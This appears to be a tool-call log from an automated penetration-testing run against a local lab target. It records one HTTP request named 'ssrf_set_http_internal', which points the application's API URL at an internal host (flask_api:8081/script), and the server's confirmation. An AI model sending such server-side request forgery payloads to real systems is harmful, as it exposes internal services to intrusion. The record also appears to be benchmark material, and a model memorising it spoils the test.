# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: ssrf_set_http_internal
- **Call ID**: 3EcDhTJ4BBlT42gxeIYnMOeLu24

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=http://flask_api:8081/script
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32862/api/set
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32862/api/set)
[info] request packet (220 bytes):
GET /api/set?url=http%3A%2F%2Fflask_api%3A8081%2Fscript HTTP/1.1
Host: 127.0.0.1:32862
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32862 is open
[info] dns: 251ns, connect: 184.938µs, server: 1.27988ms, total: 1.726458ms
[info] response: HTTP/1.1 200 OK (body size: 44)
[info] response packet [size:192] saved to /home/djx/yakit-projects/temp/http-response-2547714027.txt
[info] response packet (192 bytes):
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:44:42 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 44

API URL set to: http://flask_api:8081/script
``````````

## STDERR

(empty)
